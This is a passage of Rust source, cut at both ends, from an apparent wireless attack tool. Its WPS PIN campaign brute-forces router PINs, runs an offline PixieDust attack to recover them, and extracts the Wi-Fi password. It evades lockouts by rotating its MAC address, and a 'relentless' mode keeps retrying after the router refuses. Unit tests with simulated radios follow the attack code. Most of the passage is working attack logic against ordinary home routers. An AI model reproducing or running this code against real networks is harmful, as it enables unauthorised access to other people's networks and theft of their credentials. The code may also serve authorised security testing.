            if new_psk == old_psk {
                cx.log(format!(
                    "[bold green]verified[/bold green] PIN [cyan]{pin}[/cyan] [dim](PSK unchanged)[/dim]"
                ));
            } else if !old_psk.is_empty() {
                cx.log(format!(
                    "[bold green]verified[/bold green] PIN [cyan]{pin}[/cyan]: [bold yellow]PSK CHANGED[/bold yellow] [dim](updated below)[/dim]"
                ));
            } else {
                cx.log(format!("[bold green]verified[/bold green] PIN [cyan]{pin}[/cyan]"));
            }
            self.state.found_psk = Some(new_psk);
            self.state.phase = "done".to_string();
            return;
        }
        if out.first_half_ok() {
            let (kept, _) = split_pin(pin);
            cx.log(format!(
                "[yellow]PIN's second half changed[/yellow], first half [green]{kept}[/green] still valid; sweeping second half again"
            ));
            self.state.first_half = Some(kept);
            self.state.found_pin = None;
            self.state.found_psk = None;
            self.state.phase = "second_half".to_string();
            self.state.p2_index = 0;
            self.state.skip_middle = pin.get(4..7).map(str::to_string);
            return;
        }
        if out.result == PinResult::FirstHalfWrong {
            cx.log(
                "[red]PIN no longer valid[/red] [dim](first half wrong, restarting full sweep)[/dim]",
            );
            let first4 = pin.get(..4).unwrap_or(pin).to_string();
            self.state.first_half = None;
            self.state.found_pin = None;
            self.state.found_psk = None;
            self.state.phase = "common".to_string();
            self.state.common_index = 0;
            self.state.p1_index = 0;
            self.state.p2_index = 0;
            self.state.skip_middle = None;
            self.state.dead_first_halves = vec![first4];
        }
    }

    fn beacon_locked(&mut self) -> bool {
        if let Some(probe) = self.beacon_locked_fn.as_mut() {
            return probe();
        }
        self.array.access_point(&self.bssid).is_some_and(|ap| ap.wps_locked)
    }

    fn handle_lock(&mut self, cx: &mut CampaignContext, beacon_locked: bool, wait: bool) {
        if self.handle_lock_fn.is_some() {
            let WpsCampaign { handle_lock_fn, lock, .. } = self;
            let handler = handle_lock_fn.as_mut().expect("checked");
            handler(lock, beacon_locked, wait);
            return;
        }
        // Don't treat a silent AP (0 ACKs) as locked.
        if !beacon_locked && self.tx_ack && !self.ap_ever_acked {
            cx.log("[orange1]No ACK from AP[/orange1] [dim](retrying, no backoff)[/dim]");
            self.lock.note_progress();
            self.last_attempt_sig = None;
            return;
        }
        self.lock.begin_lock();
        self.lock_kind = Some(if beacon_locked { "hard" } else { "soft" }.to_string());
        let trigger = if beacon_locked {
            "beacon".to_string()
        } else {
            format!("{} strikes", self.lock.strikes)
        };
        if wait {
            let mut backoff = self.lock.backoff();
            if !beacon_locked && !self.lock.has_observed() {
                backoff = backoff.min(self.soft_probe.as_secs_f64());
            }
            let backoff = backoff.max(0.0);
            self.lock_end_at = Some(Instant::now() + Duration::from_secs_f64(backoff));
            self.status = "locked".to_string();
            let lock_label = if beacon_locked { "hard locked" } else { "soft-lock" };
            let align = self.cont_align();
            cx.log(format!(
                "{align} → [bright_red]{lock_label}[/bright_red] ({trigger}) [dim]waiting {backoff:.0}s[/dim]"
            ));
            self.save_state();
            let end = Instant::now() + Duration::from_secs_f64(backoff);
            let step = Duration::from_secs_f64(0.5);
            while Instant::now() < end && !cx.stopped() {
                let remaining = end.saturating_duration_since(Instant::now());
                thread::sleep(remaining.min(step));
                if self.beacon_locked() != beacon_locked {
                    break;
                }
            }
        } else {
            let align = self.cont_align();
            cx.log(format!("{align} → [bright_red]soft-lock[/bright_red] [dim]rotating MAC[/dim]"));
        }
        self.lock.end_lock();
        self.lock_kind = None;
        self.lock_end_at = None;
        self.last_attempt_sig = None;
    }

    fn halt_pixie(&mut self) {
        // Drop the handle without joining: an abandoned search keeps running
        // detached (Python's `pool.shutdown(wait=False)` + worker kill has no
        // safe std-thread equivalent, and Stop must never wait on it).
        self.pixie_worker = None;
    }

    fn teardown_inner(&mut self) {
        self.halt_pixie();
        if let Some(lease) = self.lease.as_mut() {
            if let Some(transport) = self.transport.as_mut() {
                transport.stop(lease.interface());
            }
        }
        if let Some(assoc) = self.assoc.as_mut() {
            assoc.stop();
        }
        self.transport = None;
        self.assoc = None;
    }

    fn run_pixie(&mut self, bundle: &PixieBundle, cx: &CampaignContext) -> PixieResult {
        if self.pixie_search.is_some() {
            let WpsCampaign { pixie_search, .. } = self;
            let search = pixie_search.as_mut().expect("checked");
            return search(bundle);
        }
        let recover = Arc::clone(&self.recover_pin);
        let bundle = bundle.clone();
        let (sender, receiver) = mpsc::channel();
        let handle = thread::Builder::new()
            .name("pixie search".to_string())
            .spawn(move || {
                let _ = sender.send(recover(&bundle));
            })
            .expect("spawn pixie search thread");
        self.pixie_worker = Some(handle);
        loop {
            match receiver.recv_timeout(self.pixie_poll) {
                Ok(result) => {
                    self.pixie_worker = None;
                    return result;
                }
                Err(RecvTimeoutError::Timeout) => {
                    if cx.stopped() {
                        self.halt_pixie();
                        return PixieResult::default();
                    }
                }
                Err(RecvTimeoutError::Disconnected) => {
                    self.pixie_worker = None;
                    return PixieResult::default();
                }
            }
        }
    }

    fn try_pixie(&mut self, pin: &str, out: &AttemptOutcome, cx: &mut CampaignContext) -> bool {
        if self.pixie_tried || self.state.phase == "verify" || out.pixie.is_none() {
            return false;
        }
        self.pixie_tried = true;
        let prefix = self.attempt_prefix(pin);
        cx.log(format!("{prefix} → trying [cyan]PixieDust[/] offline…"));
        let bundle = out.pixie.as_ref().expect("checked");
        let result = self.run_pixie(bundle, cx);
        let mode = result.mode.map(|mode| mode.name()).unwrap_or("UNKNOWN");
        if let Some(found) = result.pin {
            self.state.found_pin = Some(found.clone());
            self.state.phase = "verify".to_string();
            let shown = if found.is_empty() { EMPTY_PIN_LABEL } else { found.as_str() };
            let align = self.cont_align();
            cx.log(format!(
                "{align} → [bold bright_green]PixieDust found:[/] [cyan bold]{shown}[/] [dim]({mode}; verifying)[/]"
            ));
            return true;
        }
        if let Some(half) = result.first_half {
            if !out.first_half_ok() {
                self.state.first_half = Some(half.clone());
                self.state.phase = "second_half".to_string();
                self.state.p2_index = 0;
                self.state.skip_middle = None;
                let align = self.cont_align();
                cx.log(format!(
                    "{align} → [bold bright_green]PixieDust half:[/] P1 [cyan bold]{half}[/] [dim]({mode}; second half online)[/]"
                ));
                return true;
            }
        }
        if !cx.stopped() {
            let align = self.cont_align();
            cx.log(format!("{align} → [dim italic]no PixieDust matches found[/]"));
        }
        false
    }

    fn should_retry_lost_reply(
        &mut self,
        pin: &str,
        out: &AttemptOutcome,
        cx: &mut CampaignContext,
    ) -> bool {
        if out.config_error.is_some() {
            self.ap_sends_nacks = true;
        }
        let silent_half_wrong = out.via_timeout
            && self.ap_sends_nacks
            && matches!(out.result, PinResult::FirstHalfWrong | PinResult::SecondHalfWrong);
        if !silent_half_wrong {
            self.timeout_retries = 0;
            return false;
        }
        self.timeout_retries += 1;
        if self.timeout_retries > MAX_TIMEOUT_RETRIES {
            let label = self.attempt_prefix(pin);
            cx.log(format!(
                "{label} → [dim]no reply after {} tries, conceding as wrong[/dim]",
                self.timeout_retries
            ));
            self.timeout_retries = 0;
            return false;
        }
        let lost = if out.result == PinResult::FirstHalfWrong { "M5" } else { "M7" };
        let label = self.attempt_prefix(pin);
        cx.log(format!(
            "{label} → [dim]no reply (likely a lost {lost}), retrying (#{})[/dim]",
            self.timeout_retries
        ));
        self.lock.note_progress();
        true
    }

    fn attempt_prefix(&mut self, pin: &str) -> String {
        if self.last_logged_pin.as_deref() == Some(pin) {
            return self.cont_align();
        }
        self.last_logged_pin = Some(pin.to_string());
        format!("[bold cyan]{pin}[/bold cyan]")
    }

    fn cont_align(&self) -> String {
        let width = self
            .last_logged_pin
            .as_deref()
            .map(|pin| pin.chars().count())
            .filter(|width| *width > 0)
            .unwrap_or(8);
        " ".repeat(width)
    }

    fn log_attempt(
        &mut self,
        pin: &str,
        out: &AttemptOutcome,
        prev_first_half: Option<&str>,
        cx: &mut CampaignContext,
    ) {
        if out.result == PinResult::Success {
            return;
        }
        let first_half_just_confirmed =
            self.state.first_half.is_some() && prev_first_half.is_none();
        let first_half_retired = self.state.first_half.is_none() && prev_first_half.is_some();

        let sig = (pin.to_string(), out.result);
        if self.last_attempt_sig.as_ref() == Some(&sig)
            && !(first_half_just_confirmed || first_half_retired)
        {
            return;
        }
        self.last_attempt_sig = Some(sig);

        let label = self.attempt_prefix(pin);
        if first_half_just_confirmed {
            cx.log(format!(
                "{label} → [bold bright_green]first half OK[/bold bright_green] [dim bold]\\[M5][/dim bold]"
            ));
            return;
        }
        if first_half_retired {
            cx.log(format!(
                "{label} → [red]first half wrong[/red] [dim bold]\\[M4][/dim bold] [yellow](half {} was wrong, resuming the sweep)[/yellow]",
                prev_first_half.unwrap_or_default()
            ));
            return;
        }
        match out.result {
            PinResult::FirstHalfWrong => {
                cx.log(format!(
                    "{label} → [red]first half wrong[/red] [dim bold]\\[M4][/dim bold]"
                ));
            }
            PinResult::SecondHalfWrong => {
                cx.log(format!(
                    "{label} → [bold bright_red]second half wrong[/bold bright_red] [dim bold]\\[M6][/dim bold]"
                ));
            }
            PinResult::ProtoError => {
                if out.detail == "assoc failed" {
                    if self.tx_ack && !self.ap_ever_acked {
                        cx.log(format!(
                            "{label} → [orange1]no assoc[/orange1] [dim bold](0 TX ACKs)[/dim bold]"
                        ));
                    } else {
                        cx.log(format!("{label} → [orange1]no assoc response[/orange1]"));
                    }
                } else {
                    let why = if out.config_error.is_some() {
                        config_error_name(out.config_error)
                    } else if out.detail.is_empty() {
                        "?".to_string()
                    } else {
                        out.detail.clone()
                    };
                    cx.log(format!("{label} → [yellow]refused: {why}[/yellow]"));
                }
            }
            PinResult::Timeout => {
                let detail =
                    if out.detail.is_empty() { "no reply".to_string() } else { out.detail.clone() };
                cx.log(format!("{label} → [dim]{detail}[/dim]"));
            }
            PinResult::Success | PinResult::Aborted => {}
        }
    }
}

fn sleep_until_stopped(duration: Duration, cx: &CampaignContext) {
    let deadline = Instant::now() + duration;
    while !cx.stopped() {
        let now = Instant::now();
        if now >= deadline {
            break;
        }
        let remaining = deadline.saturating_duration_since(now);
        thread::sleep(remaining.min(Duration::from_millis(10)));
    }
}

impl Campaign for WpsCampaign {
    fn key(&self) -> &'static str {
        "wps"
    }

    fn button_id(&self) -> Option<&'static str> {
        Some("btn-wps-pin")
    }

    fn idle_label(&self) -> &'static str {
        "WPS PIN"
    }

    fn run_label(&self) -> &'static str {
        "Stop PIN"
    }

    fn visible(ap: &AccessPoint) -> bool
    where
        Self: Sized,
    {
        ap.encryption.to_uppercase() != "WEP" && ap.wps
    }

    fn ineligible_reason(ap: &AccessPoint) -> Option<String>
    where
        Self: Sized,
    {
        if ap.is_hidden() {
            return Some("hidden SSID: can't associate".to_string());
        }
        if ap.wps_locked { Some("WPS locked".to_string()) } else { None }
    }

    fn channel(&self) -> Option<Channel> {
        Some(self.channel)
    }

    fn check_auto_stop(&mut self) -> bool {
        self.state.phase == "done" || matches!(self.status.as_str(), "failed" | "error")
    }

    fn loop_body(&mut self, cx: &mut CampaignContext) -> Result<(), String> {
        for line in std::mem::take(&mut self.pending_logs) {
            cx.log(line);
        }
        self.status = "running".to_string();
        let bssid = Bssid::parse(&self.bssid).ok();
        let lease = self.array.lease(LeaseSpec {
            channel: self.channel,
            bssid,
            enable_rx_acks: self.tx_ack,
            active_monitor: true,
        });
        match lease {
            Ok(lease) => self.lease = Some(lease),
            Err(error) => {
                self.status = "error".to_string();
                cx.log(format!("[red]campaign error:[/red] {error}"));
                return Ok(());
            }
        }
        if let Some(mac) = self.lease.as_ref().and_then(|lease| lease.active_monitor_mac()) {
            self.our_mac = mac;
        }
        let name = self
            .target
            .ssid
            .clone()
            .filter(|ssid| !ssid.is_empty())
            .unwrap_or_else(|| self.bssid.clone());
        tracing::info!("WPS campaign start on {} (mac {})", name, hex_mac(&self.our_mac));

        if self.state.phase == "done" && self.state.found_pin.is_some() {
            cx.log("re-verifying PIN against the AP");
            self.state.phase = "verify".to_string();
        } else if self.oui_pin_count > 0 {
            cx.log(format!(
                "[dim]prioritizing [bold]{} OUI-matching default PIN(s)[/bold][/dim]",
                self.oui_pin_count
            ));
        }

        while !cx.stopped() {
            let beacon_locked = self.beacon_locked();
            if self.lock.is_locked(beacon_locked) {
                let skip_wait = !beacon_locked && self.consecutive_locks_no_progress == 0;
                self.handle_lock(cx, beacon_locked, !skip_wait);
                if cx.stopped() {
                    break;
                }
                self.consecutive_locks_no_progress += 1;
                if self.consecutive_locks_no_progress >= MAX_LOCKS_NO_PROGRESS {
                    if !self.wps.relentless {
                        self.status = "failed".to_string();
                        self.fail_reason = Some(format!(
                            "WPS stayed locked for {} cycles without PIN progress",
                            self.consecutive_locks_no_progress
                        ));
                        self.save_state();
                        break;
                    }
                    let align = self.cont_align();
                    cx.log(format!(
                        "{align} → [bold red]relentless[/bold red] [dim]still locked after {} cycles; waiting it out[/dim]",
                        self.consecutive_locks_no_progress
                    ));
                    self.consecutive_locks_no_progress = 0;
                }
                self.rotate_mac();
                continue;
            }

            let Some(pin) = self.next_pin() else {
                if self.wps.relentless && self.state.found_pin.is_none() {
                    self.sweep_cycle += 1;
                    let align = self.cont_align();
                    cx.log(format!(
                        "{align} → [bold red]relentless[/bold red] [dim]keyspace exhausted; restarting sweep (cycle {})[/dim]",
                        self.sweep_cycle
                    ));
                    self.restart_sweep();
                    let pause = self.attempt_delay.max(self.relentless_pause);
                    sleep_until_stopped(pause, cx);
                    continue;
                }
                self.status =
                    if self.state.found_pin.is_some() { "found" } else { "failed" }.to_string();
                break;
            };

            self.status = "running".to_string();
            let prev_first_half = self.state.first_half.clone();
            let prev_phase = self.state.phase.clone();
            let started = Instant::now();
            let out = self.attempt(&pin, cx);
            if self.tx_ack && !self.ap_ever_acked {
                if let Some(lease) = self.lease.as_mut() {
                    if lease.interface().acks_seen(&self.our_mac) > 0 {
                        self.ap_ever_acked = true;
                    }
                }
            }
            let elapsed = started.elapsed().as_secs_f64();
            self.attempt_ewma = 0.7 * self.attempt_ewma + 0.3 * elapsed;
            self.state.attempts += 1;

            if cx.stopped() {
                break;
            }

            if out.refused {
                self.consecutive_refusals += 1;
                let label = self.attempt_prefix(&pin);
                cx.log(format!(
                    "{label} → [yellow]{}[/yellow] [dim bold]\\[#{}][/dim bold]",
                    out.detail, self.consecutive_refusals
                ));
                if self.consecutive_refusals >= REFUSAL_BAIL {
                    if !self.wps.relentless {
                        self.status = "failed".to_string();
                        self.fail_reason = Some(format!("AP refused before M1 {REFUSAL_BAIL}×"));
                        self.save_state();
                        break;
                    }
                    let align = self.cont_align();
                    cx.log(format!(
                        "{align} → [bold red]relentless[/bold red] [dim]rotating MAC, continuing after refusal[/dim]"
                    ));
                    self.rotate_mac();
                    self.consecutive_refusals = 0;
                    let pause = self.attempt_delay.max(self.relentless_pause);
                    sleep_until_stopped(pause, cx);
                }
                continue;
            }
            self.consecutive_refusals = 0;

            if self.try_pixie(&pin, &out, cx) {
                self.save_state();
                continue;
            }

            if self.should_retry_lost_reply(&pin, &out, cx) {
                if self.state.attempts % SAVE_EVERY == 0 {
                    self.save_state();
                }
                continue;
            }

            self.apply_outcome(&pin, &out, cx);

            let verify_terminal = prev_phase == "verify"
                && !matches!(out.result, PinResult::ProtoError | PinResult::Timeout);
            if !verify_terminal && !cx.stopped() {
                self.log_attempt(&pin, &out, prev_first_half.as_deref(), cx);
            }

            if self.state.phase == "done" {
                self.save_state();
                self.status = "found".to_string();
                break;
            }
            if self.state.attempts % SAVE_EVERY == 0 {
                self.save_state();
            }
            if !self.attempt_delay.is_zero() {
                sleep_until_stopped(self.attempt_delay, cx);
            }
        }
        tracing::info!(
            "WPS campaign {} on {} after {} attempt(s){}",
            self.status,
            name,
            self.state.attempts,
            self.fail_reason.as_ref().map(|reason| format!(": {reason}")).unwrap_or_default()
        );
        Ok(())
    }

    fn teardown(&mut self) -> Result<(), String> {
        self.save_state();
        self.teardown_inner();
        self.lease = None;
        Ok(())
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::sync::Mutex;
    use std::sync::atomic::{AtomicBool as TestAtomicBool, AtomicUsize};

    use wifit3_crypto::{
        AUTHKEY_LEN, NONCE_LEN, PUBKEY_LEN, SECRET_NONCE_LEN, derive_psk, e_or_r_hash,
    };
    use wifit3_types::models::Client;
    use wifit3_types::newtypes::SsidBytes;
    use wifit3_wireless::radio::{RadioInterface, RxCallback};
    use wifit3_wireless::station::{AssocState, Association};

    use crate::wps::PixieMode;

    const BSSID: &str = "02:00:00:00:00:ff";
    const ARMED_MAC: [u8; 6] = [0x02, 0x11, 0x22, 0x33, 0x44, 0x55];

    fn temp_dir(tag: &str) -> PathBuf {
        let nanos = SystemTime::now().duration_since(UNIX_EPOCH).unwrap().as_nanos();
        let dir = std::env::temp_dir()
            .join(format!("wifit3-audit-pin-{tag}-{}-{nanos}", std::process::id()));
        std::fs::create_dir_all(&dir).unwrap();
        dir
    }

    fn target(bssid: &str, ssid: &str, ch: u8) -> AccessPoint {
        let mut ap = AccessPoint::new(Bssid::parse(bssid).expect("bssid"));
        ap.ssid = Some(ssid.to_string());
        ap.ssid_bytes = Some(SsidBytes::new(ssid.as_bytes()));
        ap.channel = Channel::new(ch);
        ap
    }

    fn target_default() -> AccessPoint {
        target(BSSID, "Net", 1)
    }

    struct FakeIface;

    impl RadioInterface for FakeIface {
        fn current_channel(&self) -> Channel {
            Channel::new(1)
        }
        fn set_channel(&mut self, _channel: Channel) -> io::Result<()> {
            Ok(())
        }
        fn send_no_wait(&mut self, _frame: &[u8]) -> io::Result<()> {
            Ok(())
        }
        fn send_until_ack(&mut self, _frame: &[u8], _max_retries: usize) -> io::Result<bool> {
            Ok(true)
        }
        fn enable_rx_acks(&mut self) -> io::Result<()> {
            Ok(())
        }
        fn disable_rx_acks(&mut self) -> io::Result<()> {
            Ok(())
        }
        fn register_rx_callback(&mut self, _callback: RxCallback) -> u64 {
            0
        }
        fn unregister_rx_callback(&mut self, _id: u64) {}
    }

    struct FakeLease {
        iface: FakeIface,
        released: Arc<TestAtomicBool>,
    }

    impl RadioLease for FakeLease {
        fn interface(&mut self) -> &mut dyn RadioInterface {
            &mut self.iface
        }
        fn active_monitor_mac(&self) -> Option<[u8; 6]> {
            Some(ARMED_MAC)
        }
        fn set_random_mac(&mut self) -> io::Result<[u8; 6]> {
            Ok(ARMED_MAC)
        }
    }

    impl Drop for FakeLease {
        fn drop(&mut self) {
            self.released.store(true, Ordering::SeqCst);
        }
    }

    struct FakeArray {
        ap: AccessPoint,
        leased: Arc<Mutex<Vec<LeaseSpec>>>,
        released: Arc<TestAtomicBool>,
        lease_error: bool,
    }

    impl FakeArray {
        fn new(ap: AccessPoint) -> Self {
            Self { ap, leased: Arc::default(), released: Arc::default(), lease_error: false }
        }
    }

    impl RadioArray for FakeArray {
        fn wait_until(
            &self,
            condition: &mut dyn FnMut() -> bool,
            _timeout: Duration,
            _poll: Duration,
        ) -> bool {
            condition()
        }
        fn lease(&self, spec: LeaseSpec) -> io::Result<Box<dyn RadioLease + Send>> {
            if self.lease_error {
                return Err(io::Error::other("no interface available to lease"));
            }
            self.leased.lock().unwrap().push(spec);
            Ok(Box::new(FakeLease { iface: FakeIface, released: Arc::clone(&self.released) }))
        }
        fn access_point(&self, bssid: &str) -> Option<AccessPoint> {
            self.ap.bssid.to_string().eq_ignore_ascii_case(bssid).then(|| self.ap.clone())
        }
        fn clients(&self) -> Vec<(String, Client)> {
            Vec::new()
        }
        fn forged_macs(&self) -> Vec<String> {
            Vec::new()
        }
        fn guessid(&self, _ap: &AccessPoint) -> String {
            String::new()
        }
        fn decloak(
            &self,
            _ap: &AccessPoint,
            _ssid: &str,
            _method: &str,
            _reveal_frame: Option<Vec<u8>>,
        ) {
        }
        fn set_handshake_pmkid_akm(&self, _bssid: &str, _client_mac: &str, _akm: u8) {}
    }

    struct DummyAssociation;

    impl Association for DummyAssociation {
        fn start(&mut self) {}
        fn stop(&mut self) {}
        fn authenticate(&mut self) -> bool {
            true
        }
        fn auth_status(&self) -> Option<u16> {
            None
        }
        fn associate(&mut self, _attempts: usize) -> bool {
            true
        }
        fn fail_reason(&self) -> Option<String> {
            None
        }
        fn associate_as(&mut self, _ssid_bytes: &[u8]) -> Option<u16> {
            Some(0)
        }
        fn state(&self) -> AssocState {
            AssocState::Associated
        }
        fn assoc_req_frame(&self, _ssid_bytes: &[u8]) -> Vec<u8> {
            Vec::new()
        }
    }

    fn dummy_association_builder() -> AssociationBuilder {
        Box::new(move |_iface: &mut dyn RadioInterface, _our_mac: [u8; 6]| {
            Box::new(DummyAssociation) as Box<dyn Association>
        })
    }

    fn campaign_for(ap: AccessPoint, dir: &Path) -> WpsCampaign {
        WpsCampaign::new(Box::new(FakeArray::new(ap.clone())), ap, dummy_association_builder())
            .with_state_dir(dir.to_path_buf())
    }

    fn context_with_stop(
        stop: Arc<TestAtomicBool>,
    ) -> (CampaignContext, Arc<Mutex<Vec<String>>>, Arc<TestAtomicBool>) {
        let logs: Arc<Mutex<Vec<String>>> = Arc::default();
        let sink = Arc::clone(&logs);
        let cx = CampaignContext::new(
            Arc::clone(&stop),
            Box::new(move |message| sink.lock().unwrap().push(message)),
        );
        (cx, logs, stop)
    }

    fn context() -> (CampaignContext, Arc<Mutex<Vec<String>>>, Arc<TestAtomicBool>) {
        context_with_stop(Arc::new(TestAtomicBool::new(false)))
    }

    fn logs_of(logs: &Arc<Mutex<Vec<String>>>) -> Vec<String> {
        logs.lock().unwrap().clone()
    }

    fn run_loop_with_stop(campaign: &mut WpsCampaign, stop: &Arc<TestAtomicBool>) -> Vec<String> {
        let (mut cx, logs, _stop) = context_with_stop(Arc::clone(stop));
        campaign.loop_body(&mut cx).expect("loop body");
        logs_of(&logs)
    }

    fn run_loop(campaign: &mut WpsCampaign) {
        let stop = Arc::new(TestAtomicBool::new(false));
        let _ = run_loop_with_stop(campaign, &stop);
    }

    fn run_loop_logged(campaign: &mut WpsCampaign) -> Vec<String> {
        let stop = Arc::new(TestAtomicBool::new(false));
        run_loop_with_stop(campaign, &stop)
    }

    fn scripted_outcome(known_pin: &str, psk: &str, pin: &str) -> AttemptOutcome {
        let (first, _) = split_pin(pin);
        let known_first: String = known_pin.chars().take(4).collect();
        if first != known_first {
            return AttemptOutcome {
                result: PinResult::FirstHalfWrong,
                pin: pin.to_string(),
                ..AttemptOutcome::default()
            };
        }
        if pin == known_pin {
            return AttemptOutcome {
                result: PinResult::Success,
                pin: pin.to_string(),
                psk: Some(psk.to_string()),
                ssid: Some("Net".to_string()),
                ..AttemptOutcome::default()
            };
        }
        AttemptOutcome {
            result: PinResult::SecondHalfWrong,
            pin: pin.to_string(),
            ..AttemptOutcome::default()
        }
    }

    fn scripted_try(
        known_pin: &str,
        psk: &str,
        tried: Arc<Mutex<Vec<String>>>,
    ) -> impl FnMut(&CampaignState, usize, &str) -> AttemptOutcome + Send + 'static {
        let known_pin = known_pin.to_string();
        let psk = psk.to_string();
        move |_state, _cycle, pin| {
            tried.lock().unwrap().push(pin.to_string());
            scripted_outcome(&known_pin, &psk, pin)
        }
    }

    fn write_done_state(dir: &Path, found_pin: &str, found_psk: &str, bssid: &str) -> PathBuf {
        let path = state_path(dir, bssid);
        let text = serde_json::json!({
            "bssid": bssid,
            "phase": "done",
            "found_pin": found_pin,
            "found_psk": found_psk,
        })
        .to_string();
        std::fs::write(&path, text).unwrap();
        path
    }

    fn pixie_pin() -> String {
        full_pin("1357", "246")
    }

    fn pixie_bundle(pin: &str, e_s1: &[u8], e_s2: &[u8]) -> PixieBundle {
        let authkey = vec![0x11u8; AUTHKEY_LEN];
        let pke = vec![0x22u8; PUBKEY_LEN];
        let pkr = vec![0x33u8; PUBKEY_LEN];
        let (psk1, psk2) = derive_psk(&authkey, pin).expect("ascii pin");
        let mut e_nonce = vec![0x44u8; NONCE_LEN];
        e_nonce[0] = 0xc4;
        PixieBundle {
            e_hash1: e_or_r_hash(&authkey, e_s1, &psk1, &pke, &pkr).to_vec(),
            e_hash2: e_or_r_hash(&authkey, e_s2, &psk2, &pke, &pkr).to_vec(),
            pke,
            pkr,
            e_nonce,
            authkey,
        }
    }

    struct Gate {
        started: Arc<TestAtomicBool>,
        release: Arc<TestAtomicBool>,
    }

    impl Gate {
        fn new() -> Self {
            Self {
                started: Arc::new(TestAtomicBool::new(false)),
                release: Arc::new(TestAtomicBool::new(false)),
            }
        }

        fn recover(&self) -> impl Fn(&PixieBundle) -> PixieResult + Send + Sync + 'static {
            let started = Arc::clone(&self.started);
            let release = Arc::clone(&self.release);
            move |_bundle: &PixieBundle| {
                started.store(true, Ordering::SeqCst);
                let deadline = Instant::now() + Duration::from_secs(5);
                while !release.load(Ordering::SeqCst) && Instant::now() < deadline {
                    thread::sleep(Duration::from_millis(1));
                }
                PixieResult {
                    pin: Some("99999999".to_string()),
                    mode: None,
                    found: true,
                    first_half: None,
                }
            }
        }

        fn spawn_stop(&self, stop: Arc<TestAtomicBool>) -> thread::JoinHandle<()> {
            let started = Arc::clone(&self.started);
            thread::spawn(move || {
                let deadline = Instant::now() + Duration::from_secs(5);
                while !started.load(Ordering::SeqCst) {
                    if Instant::now() >= deadline {
                        break;
                    }
                    thread::sleep(Duration::from_millis(1));
                }
                stop.store(true, Ordering::SeqCst);
            })
        }

        fn release(&self) {
            self.release.store(true, Ordering::SeqCst);
        }
    }

    fn parked_worker(gate: &Gate) -> thread::JoinHandle<()> {
        let release = Arc::clone(&gate.release);
        thread::spawn(move || {
            while !release.load(Ordering::SeqCst) {
                thread::sleep(Duration::from_millis(1));
            }
        })
    }

    // ----- sweep progression -----------------------------------------------------

    #[test]
    fn campaign_finds_common_pin_fast() {
        let dir = temp_dir("common-fast");
        let known = "12345670";
        let tried: Arc<Mutex<Vec<String>>> = Arc::default();
        let mut campaign = campaign_for(target_default(), &dir)
            .with_known_pins(|_| Vec::new())
            .with_try(scripted_try(known, "pw", Arc::clone(&tried)));
        run_loop(&mut campaign);
        assert_eq!(campaign.state.found_pin.as_deref(), Some(known));
        assert_eq!(tried.lock().unwrap().len(), 1);
        assert_eq!(campaign.status(), "found");
    }

    #[test]
    fn campaign_resumes_the_sweep_when_a_pixie_half_is_wrong() {
        let dir = temp_dir("pixie-wrong-half");
        let known = full_pin("0001", "000");
        let zero = [0u8; SECRET_NONCE_LEN];
        let tried: Arc<Mutex<Vec<String>>> = Arc::default();
        let stop = Arc::new(TestAtomicBool::new(false));
        let tried_for_try = Arc::clone(&tried);
        let known_for_try = known.clone();
        let stop_for_try = Arc::clone(&stop);
        let mut campaign = campaign_for(target_default(), &dir)
            .with_known_pins(|_| Vec::new())
            .with_try(move |_state, _cycle, pin| {
                let count = {
                    let mut tried = tried_for_try.lock().unwrap();
                    tried.push(pin.to_string());
                    tried.len()
                };
                if count >= 40 {
                    stop_for_try.store(true, Ordering::SeqCst);
                }
                let mut out = scripted_outcome(&known_for_try, "pw", pin);
                if count == 1 {
                    out.pixie = Some(pixie_bundle(&known_for_try, &zero, &zero));
                }
                out
            })
            .with_pixie_search(|_bundle| PixieResult {
                pin: None,
                mode: Some(PixieMode::Rtl819x),
                found: false,
                first_half: Some("9999".to_string()),
            });
        let _logs = run_loop_with_stop(&mut campaign, &stop);
        let wrong = full_pin("9999", "000");
        assert_eq!(campaign.status(), "found");
        assert_eq!(campaign.state.found_pin.as_deref(), Some(known.as_str()));
        assert!(campaign.state.dead_first_halves.iter().any(|half| half == "9999"));
        let tried = tried.lock().unwrap();
        assert_eq!(tried.get(1).map(String::as_str), Some(wrong.as_str()));
        assert_eq!(tried.iter().filter(|pin| pin.as_str() == wrong).count(), 1);
    }

    #[test]
    fn campaign_verifies_and_reports_an_empty_pin() {
        let dir = temp_dir("empty-pin");
        let zero = [0u8; SECRET_NONCE_LEN];
        let tried: Arc<Mutex<Vec<String>>> = Arc::default();
        let tried_for_try = Arc::clone(&tried);
        let mut campaign = campaign_for(target_default(), &dir)
            .with_known_pins(|_| Vec::new())
            .with_try(move |_state, _cycle, pin| {
                let count = {
                    let mut tried = tried_for_try.lock().unwrap();
                    tried.push(pin.to_string());
                    tried.len()
                };
                let mut out = scripted_outcome("", "pw", pin);
                if count == 1 {
                    out.pixie = Some(pixie_bundle("", &zero, &zero));
                }
                out
            })
            .with_pixie_search(|_bundle| PixieResult {
                pin: Some(String::new()),
                mode: Some(PixieMode::NullSecret),
                found: true,
                first_half: None,
            });
        let logs = run_loop_logged(&mut campaign);
        assert_eq!(campaign.status(), "found");
        assert_eq!(campaign.state.found_pin.as_deref(), Some(""));
        assert_eq!(campaign.state.found_psk.as_deref(), Some("pw"));
        let tried = tried.lock().unwrap();
        assert_eq!(tried.len(), 2);
        assert_eq!(tried[0], COMMON_PINS[0]);
        assert!(tried[1].is_empty());
        assert!(logs.iter().any(|line| line.contains(EMPTY_PIN_LABEL)));
        assert!(run_progress_line(&campaign.state).is_none());
    }

    // ----- PixieDust offload -----------------------------------------------------

    #[test]
    fn pixie_runs_on_a_detached_thread_without_subprocesses() {
        let dir = temp_dir("pixie-thread");
        let zero = [0u8; SECRET_NONCE_LEN];
        let expected_pin = pixie_pin();
        let mut campaign = campaign_for(target_default(), &dir);
        let (cx, _logs, _stop) = context();
        let bundle = pixie_bundle(&expected_pin, &zero, &zero);
        let result = campaign.run_pixie(&bundle, &cx);
        assert!(result.found);
        assert_eq!(result.pin.as_deref(), Some(expected_pin.as_str()));
        assert_eq!(result.mode, Some(PixieMode::NullSecret));
        assert!(campaign.pixie_worker.is_none());
    }

    #[test]
    fn stop_abandons_the_pixie_search() {
        let dir = temp_dir("pixie-stop");
        let zero = [0u8; SECRET_NONCE_LEN];
        let gate = Gate::new();
        let expected_pin = pixie_pin();
        let mut campaign = campaign_for(target_default(), &dir)
            .with_recover_pin(gate.recover())
            .with_pixie_poll(Duration::from_millis(1));
        let (cx, _logs, stop) = context();
